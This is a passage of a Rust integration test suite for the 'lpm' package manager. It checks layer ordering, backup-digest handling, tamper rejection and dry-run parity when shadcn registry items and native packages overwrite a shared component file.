                "files": [{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// NEW\n" }]
            })))
            .mount(&case_server)
            .await;
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", case_server.uri()) }),
        );
        p.write_file("src/components/ui/Shared.tsx", "// DISK\n");
        let mut co = make_ow(&p, "@t/co", "// USER\n", "// DISK\n", Some(1));
        co["source"] = json!({
            "kind": "shadcn",
            "url": format!("{}/r/co.json", case_server.uri()),
            "itemDigest": "sha256:1111",
            "itemName": "co"
        });
        p.write_file(&backup_rel("@t/co", mp), "// TAMPERED\n");
        let mut old = make_cr("// OLD\n", Some(1));
        old["source"] = json!({
            "kind": "shadcn",
            "url": format!("{}/r/old.json", case_server.uri()),
            "itemDigest": "sha256:2222",
            "itemName": "old"
        });
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": { "@t/co": co, "@t/old": old }
            }))
            .unwrap(),
        );
        let dry = lpm(&p)
            .args([
                "add",
                "@t/old",
                "@t/adopter",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real = lpm(&p)
            .args([
                "add",
                "@t/old",
                "@t/adopter",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(
            !dry.status.success(),
            "dry-run must reject tampered out-of-graph co-owner on unmanaged transferred case-only rename skip"
        );
        assert!(
            !real.status.success(),
            "real run must also reject tampered out-of-graph co-owner on unmanaged transferred case-only rename skip"
        );
    }
}

#[tokio::test]
async fn shadcn_backfill_prefix_budget_ranked_detours_create_split_buried_multihop_and_mixed_dry_run_parity()
 {
    use sha2::{Digest, Sha256};

    let sha256_str = |s: &str| {
        let mut h = Sha256::new();
        h.update(s.as_bytes());
        format!("sha256-{}", hex::encode(h.finalize()))
    };
    let backup_rel = |pkg: &str, mp: &str| {
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update([0u8]);
        h.update(mp.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };
    let mp = "src/components/ui/shared.tsx";

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let make_ow = |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>| {
        p.write_file(&backup_rel(pkg, mp), bak);
        let mut entry = json!({
            "source": "shared.tsx",
            "digest": sha256_str(inst),
            "action": "overwrite",
            "originalDigest": sha256_str(bak),
        });
        if let Some(l) = layer {
            entry["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: entry } })
    };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut entry = json!({
            "source": "shared.tsx",
            "digest": sha256_str(inst),
            "action": "create",
        });
        if let Some(l) = layer {
            entry["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: entry } })
    };

    // Part 1: Prefix budget respects `pinned[0].layer - 1` and prefers
    // non-default `originalMode` prefix edges over tail cycles.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        let mut z_orig = make_ow(&p, "z_orig", "// A\n", "// B\n", None);
        z_orig["files"][mp]["originalMode"] = json!(0o600);
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "a1": make_ow(&p, "a1", "// A\n", "// C\n", None),
                    "a2": make_ow(&p, "a2", "// C\n", "// B\n", None),
                    "a3": make_ow(&p, "a3", "// B\n", "// D\n", None),
                    "a4": make_ow(&p, "a4", "// D\n", "// A\n", None),
                    "p2": make_ow(&p, "p2", "// B\n", "// A\n", Some(2)),
                    "z_orig": z_orig,
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["z_orig"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(7)
        );
    }

    // Part 2: Prefix reservation keeps a live recreated `Create(disk_digest)`
    // available for Pass 5 instead of burying it below `pinned[0]@2`.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "u1": make_ow(&p, "u1", "// U\n", "// A\n", None),
                    "p2": make_ow(&p, "p2", "// A\n", "// B\n", Some(2)),
                    "cr": make_cr("// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let mut layers_p2: Vec<u64> = ["u1", "p2", "cr"]
            .into_iter()
            .map(|k| st["packages"][k]["files"][mp]["layer"].as_u64().unwrap())
            .collect();
        layers_p2.sort_unstable();
        assert_eq!(layers_p2, vec![1, 2, 3]);
        assert_eq!(
            st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
    }

    // Part 3: Minimal prefix leaves explicit interior gap cycles (`2..5`),
    // cyclic tails, and edited tails intact.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "u0": make_cr("// A\n", None),
                    "p0": make_ow(&p, "p0", "// A\n", "// B\n", Some(2)),
                    "u1": make_ow(&p, "u1", "// B\n", "// A\n", None),
                    "u2": make_ow(&p, "u2", "// A\n", "// B\n", None),
                    "p1": make_ow(&p, "p1", "// B\n", "// C\n", Some(5)),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["u0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["p0"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["u1"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(5));
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "u0": make_cr("// A\n", None),
                    "p1": make_ow(&p, "p1", "// A\n", "// B\n", Some(2)),
                    "u1": make_ow(&p, "u1", "// B\n", "// C\n", None),
                    "u2": make_ow(&p, "u2", "// C\n", "// A\n", None),
                    "u3": make_ow(&p, "u3", "// A\n", "// C\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["u0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["u1"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["u3"]["files"][mp]["layer"].as_u64(), Some(5));
    }

    // Part 4: Pinned `Create(A)@1` seeds dead-branch preservation in the following slot.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_cr("// A\n", Some(1)),
                    "u1": make_ow(&p, "u1", "// A\n", "// B\n", None),
                    "u2": make_ow(&p, "u2", "// B\n", "// C\n", None),
                    "u3": make_ow(&p, "u3", "// B\n", "// D\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["u1"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["u3"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(4));
        for pkg in ["@t/top", "u2", "u3", "u1", "p0"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert!(!p.file_exists(mp));
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // Part 5: `allow_split_at_pref` splits a cycle trail instead of hoisting `Create`.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "g0": make_cr("// Z\n", None),
                    "u0": make_ow(&p, "u0", "// Z\n", "// B\n", None),
                    "x1": make_ow(&p, "x1", "// B\n", "// A\n", None),
                    "y1": make_ow(&p, "y1", "// B\n", "// D\n", None),
                    "c1": make_ow(&p, "c1", "// B\n", "// C\n", None),
                    "c2": make_ow(&p, "c2", "// C\n", "// B\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["g0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["u0"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["x1"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["y1"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["c1"]["files"][mp]["layer"].as_u64(), Some(5));
        assert_eq!(st["packages"]["c2"]["files"][mp]["layer"].as_u64(), Some(6));
        for pkg in ["@t/top", "c2", "c1"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p.read_file(mp), "// B\n");
    }

    // Part 6: Multi-hop buried-layer guard & pure-unlayered departed overwrite guard.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        let mut s_z = make_cr("// A\n", None);
        s_z["source"] = json!({
            "kind": "shadcn",
            "url": "https://example.com/r/z.json",
            "itemDigest": "sha256:1111",
            "itemName": "z"
        });
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_cr("// X\n", Some(1)),
                    "u1": make_ow(&p, "u1", "// X\n", "// A\n", None),
                    "u2": make_ow(&p, "u2", "// A\n", "// Y\n", None),
                    "p2": make_ow(&p, "p2", "// Y\n", "// C\n", Some(4)),
                    "@s/z": s_z,
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@s/z"]["files"][mp]["layer"].as_u64(),
            Some(5)
        );
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        let mut s_z = make_cr("// A\n", None);
        s_z["source"] = json!({
            "kind": "shadcn",
            "url": "https://example.com/r/z.json",
            "itemDigest": "sha256:1111",
            "itemName": "z"
        });
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "u0": make_cr("// X\n", None),
                    "u1": make_ow(&p, "u1", "// X\n", "// A\n", None),
                    "u2": make_ow(&p, "u2", "// A\n", "// C\n", None),
                    "@s/z": s_z,
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@s/z"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
    }

    // Part 7: `ranked_interior_edges` stops at higher-ranked bridge vertices so
    // parallel detours cannot let Pass 4a steal live backwards chords.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// X\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_cr("// A\n", Some(1)),
                    "u1": make_ow(&p, "u1", "// A\n", "// X\n", None),
                    "u2": make_ow(&p, "u2", "// X\n", "// B\n", None),
                    "d1": make_ow(&p, "d1", "// A\n", "// Y\n", None),
                    "d2": make_ow(&p, "d2", "// Y\n", "// Z\n", None),
                    "d3": make_ow(&p, "d3", "// Z\n", "// B\n", None),
                    "p1": make_ow(&p, "p1", "// B\n", "// C\n", Some(7)),
                    "u3": make_ow(&p, "u3", "// B\n", "// X\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let top_x = st["packages"]["u1"]["files"][mp]["layer"].as_u64() == Some(8)
            || st["packages"]["u3"]["files"][mp]["layer"].as_u64() == Some(8);
        assert!(top_x, "layer 8 must be a live X producer (u1 or u3): {st}");
    }

    // Part 8: Self-loop mode partitioning keeps default-mode top self-loop on top
    // while splicing only non-default-mode self-loops before `pinned[0]@2`.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        let mut a = make_ow(&p, "a", "// A\n", "// A\n", None);
        a["files"][mp]["originalMode"] = json!(0o600);
        let mut b = make_ow(&p, "b", "// A\n", "// B\n", Some(2));
        b["files"][mp]["originalMode"] = json!(0o644);
        let mut c = make_ow(&p, "c", "// B\n", "// A\n", Some(3));
        c["files"][mp]["originalMode"] = json!(0o644);
        let mut d_top = make_ow(&p, "d_top", "// A\n", "// A\n", None);
        d_top["files"][mp]["originalMode"] = json!(0o644);
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": { "a": a, "b": b, "c": c, "d_top": d_top }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["a"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["b"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["c"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(
            st["packages"]["d_top"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
    }

    // Part 9: Memoized repeated gap-pinned hub scale guard (1,500 gap-pinned +
    // 1,500-edge unlayered chain completes linearly in < 3s).
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// EDITED\n");
        let n = 1500usize;
        let a_dig = sha256_str("// A\n");
        let z_dig = sha256_str("// Z\n");
        let mut pkgs = serde_json::Map::new();
        for i in 0..n {
            pkgs.insert(
                format!("pin-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": {
                        mp: {
                            "source": "shared.tsx",
                            "digest": a_dig,
                            "action": "overwrite",
                            "originalDigest": a_dig,
                            "layer": (i * 2 + 1) as u64
                        }
                    }
                }),
            );
        }
        pkgs.insert(
            "za".to_string(),
            json!({
                "version": "1.0.0",
                "files": {
                    mp: {
                        "source": "shared.tsx",
                        "digest": a_dig,
                        "action": "overwrite",
                        "originalDigest": z_dig
                    }
                }
            }),
        );
        for i in 0..n {
            let from_d = if i == 0 {
                a_dig.clone()
            } else {
                sha256_str(&format!("// X-{i}\n"))
            };
            let to_d = sha256_str(&format!("// X-{}\n", i + 1));
            pkgs.insert(
                format!("chain-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": {
                        mp: {
                            "source": "shared.tsx",
                            "digest": to_d,
                            "action": "overwrite",
                            "originalDigest": from_d
                        }
                    }
                }),
            );
        }
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({ "schemaVersion": 4, "packages": pkgs }))
                .unwrap(),
        );
        let start = std::time::Instant::now();
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--dry-run",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let elapsed = start.elapsed();
        assert!(
            elapsed < std::time::Duration::from_secs(3),
            "3,000-record repeated-hub gap-pinned backfill took {elapsed:?} (expected linear)"
        );
    }

    // Part 10: Consecutive contiguous seam fallback avoids dumping interior cycles
    // below `Create(A)@1`.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_cr("// A\n", Some(1)),
                    "p2": make_ow(&p, "p2", "// A\n", "// B\n", Some(2)),
                    "p3": make_ow(&p, "p3", "// B\n", "// C\n", Some(3)),
                    "u1": make_ow(&p, "u1", "// B\n", "// D\n", None),
                    "u2": make_ow(&p, "u2", "// D\n", "// B\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["u1"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["p3"]["files"][mp]["layer"].as_u64(), Some(5));
        for pkg in ["@t/top", "p3", "u2", "u1", "p2", "p1"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert!(!p.file_exists(mp));
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // Part 11: Multi-package native `--dry-run` relink parity, co-owner digest
    // refresh parity, and mixed shadcn + native `--dry-run` handoff parity.
    {
        let lpm_mock = MockRegistry::start().await;
        for (pkg, v1, v2) in [
            ("native-a", "// A1\n", "// A2\n"),
            ("native-b", "// B1\n", "// B2\n"),
        ] {
            let t1 = crate::support::mock_registry::make_tarball_with_files(
                pkg,
                "1.0.0",
                &[
                    (
                        "lpm.config.json",
                        br#"{"ecosystem":"js","files":[{"src":"shared.tsx"}]}"#,
                    ),
                    ("shared.tsx", v1.as_bytes()),
                ],
            );
            let t2 = crate::support::mock_registry::make_tarball_with_files(
                pkg,
                "2.0.0",
                &[
                    (
                        "lpm.config.json",
                        br#"{"ecosystem":"js","files":[{"src":"shared.tsx"}]}"#,
                    ),
                    ("shared.tsx", v2.as_bytes()),
                ],
            );
            lpm_mock
                .with_package_metadata_and_tarballs(
                    pkg,
                    json!({
                        "name": pkg,
                        "dist-tags": { "latest": "2.0.0" },
                        "versions": {
                            "1.0.0": {
                                "name": pkg,
                                "version": "1.0.0",
                                "dist": {
                                    "tarball": lpm_mock.tarball_url(pkg, "1.0.0"),
                                    "integrity": crate::support::mock_registry::compute_integrity(&t1)
                                }
                            },
                            "2.0.0": {
                                "name": pkg,
                                "version": "2.0.0",
                                "dist": {
                                    "tarball": lpm_mock.tarball_url(pkg, "2.0.0"),
                                    "integrity": crate::support::mock_registry::compute_integrity(&t2)
                                }
                            }
                        }
                    }),
                    &[("1.0.0", t1), ("2.0.0", t2)],
                )
                .await;
        }

        // 11a: Two layered native Overwrites relinking together in `--dry-run`.
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        p.write_file(mp, "// B1\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "native-a": make_ow(&p, "native-a", "// U\n", "// A1\n", Some(1)),
                    "native-b": make_ow(&p, "native-b", "// A1\n", "// B1\n", Some(2)),
                }
            }))
            .unwrap(),
        );
        crate::support::lpm_with_registry(&p, &lpm_mock.url())
            .args([
                "add",
                "native-a@2.0.0",
                "native-b@2.0.0",
                "--path",
                "src/components/ui",
                "--force",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();

        // 11b: Two layer-1 Create co-owners updated without `--force` report
        // `overwrite, overwrite` in both `--dry-run` and real delivery.
        let p_co = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        p_co.write_file(mp, "// OLD\n");
        p_co.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "native-a": make_cr("// OLD\n", Some(1)),
                    "native-b": make_cr("// OLD\n", Some(1)),
                }
            }))
            .unwrap(),
        );
        let dry_co = crate::support::lpm_with_registry(&p_co, &lpm_mock.url())
            .args([
                "add",
                "native-a@2.0.0",
                "native-b@2.0.0",
                "--path",
                "src/components/ui",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(dry_co.status.success());
        let dry_co_json: serde_json::Value = serde_json::from_slice(&dry_co.stdout).unwrap();
        assert_eq!(dry_co_json["items"][0]["files"][0]["action"], "overwrite");
        assert_eq!(dry_co_json["items"][1]["files"][0]["action"], "overwrite");

        // 11c: Mixed shadcn + native `--dry-run` passes shadcn's planned writes
        // to native preview (`create, skip` without `--force`).
        let p_mix = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p_mix,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        let dry_mix = crate::support::lpm_with_registry(&p_mix, &lpm_mock.url())
            .args([
                "add",
                "@t/top",
                "native-a@2.0.0",
                "--path",
                "src/components/ui",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(dry_mix.status.success());
        let dry_mix_json: serde_json::Value = serde_json::from_slice(&dry_mix.stdout).unwrap();
        assert_eq!(dry_mix_json["items"][0]["files"][0]["action"], "create");
        assert_eq!(dry_mix_json["items"][1]["files"][0]["action"], "skip");
    }
}

#[tokio::test]
async fn shadcn_backfill_multi_strategy_scc_scale_and_mixed_dry_run_handoff_parity() {
    use serde_json::json;
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    let shadcn_server = MockServer::start().await;
    for (name, files, deps) in [
        (
            "top",
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n" }]),
            json!([]),
        ),
        (
            "top-upper",
            json!([{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// TOP-UPPER\n" }]),
            json!([]),
        ),
        (
            "s-drop",
            json!([{ "path": "ui/other.tsx", "type": "registry:ui", "content": "// OTHER\n" }]),
            json!([]),
        ),
        (
            "s-v2",
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// SHAD2\n" }]),
            json!([]),
        ),
        (
            "s-dep",
            json!([{ "path": "ui/dep.tsx", "type": "registry:ui", "content": "// DEP\n" }]),
            json!(["clsx@^2.0.0"]),
        ),
        (
            "s-nested",
            json!([{ "path": "ui/sub/child.tsx", "type": "registry:ui", "content": "// CHILD\n" }]),
            json!([]),
        ),
        (
            "s-parent-drop-regdep",
            json!([{ "path": "ui/parent.tsx", "type": "registry:ui", "content": "// PARENT\n" }]),
            json!([]),
        ),
    ] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": name,
                "type": "registry:ui",
                "dependencies": deps,
                "files": files
            })))
            .mount(&shadcn_server)
            .await;
    }

    let mp = "src/components/ui/shared.tsx";
    let digest_of = |s: &str| {
        use sha2::{Digest as _, Sha256};
        format!("sha256-{}", hex::encode(Sha256::digest(s.as_bytes())))
    };
    let backup_rel = |pkg: &str, rel: &str| {
        use sha2::{Digest as _, Sha256};
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update(b"\0");
        h.update(rel.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };
    let make_ow_mode =
        |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>, mode: u32| {
            let bp = backup_rel(pkg, mp);
            p.write_file(&bp, bak);
            let mut f = json!({
                "source": "shared.tsx",
                "digest": digest_of(inst),
                "action": "overwrite",
                "originalDigest": digest_of(bak),
                "originalMode": mode,
            });
            if let Some(l) = layer {
                f["layer"] = json!(l);
            }
            json!({ "version": "1.0.0", "files": { mp: f } })
        };
    let make_ow = |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>| {
        make_ow_mode(p, pkg, bak, inst, layer, 0o644)
    };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut f = json!({
            "source": "shared.tsx",
            "digest": digest_of(inst),
            "action": "create",
        });
        if let Some(l) = layer {
            f["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: f } })
    };
    let make_shadcn_cr = |pkg: &str, inst: &str, layer: Option<u64>| {
        let mut rec = make_cr(inst, layer);
        rec["source"] = json!({
            "kind": "shadcn",
            "url": format!("{}/r/{}.json", shadcn_server.uri(), pkg),
            "itemDigest": "sha256-old",
            "itemName": pkg,
        });
        rec
    };
    let make_shadcn_ow = |p: &TempProject,
                          pkg_key: &str,
                          item_name: &str,
                          bak: &str,
                          inst: &str,
                          layer: Option<u64>| {
        let mut rec = make_ow(p, pkg_key, bak, inst, layer);
        rec["source"] = json!({
            "kind": "shadcn",
            "url": format!("{}/r/{}.json", shadcn_server.uri(), item_name),
            "itemDigest": "sha256-old",
            "itemName": item_name,
        });
        rec
    };

    let setup = || {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p
    };

    // Part 1: Prefix reserved before Pass 2 so live tail never steals prefix edges
    // (`U->A (0600), A->B, B->A@3, A->C, C->B`, disk=`B`).
    {
        let p = setup();
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "u1": make_ow_mode(&p, "u1", "// U\n", "// A\n", None, 0o600),
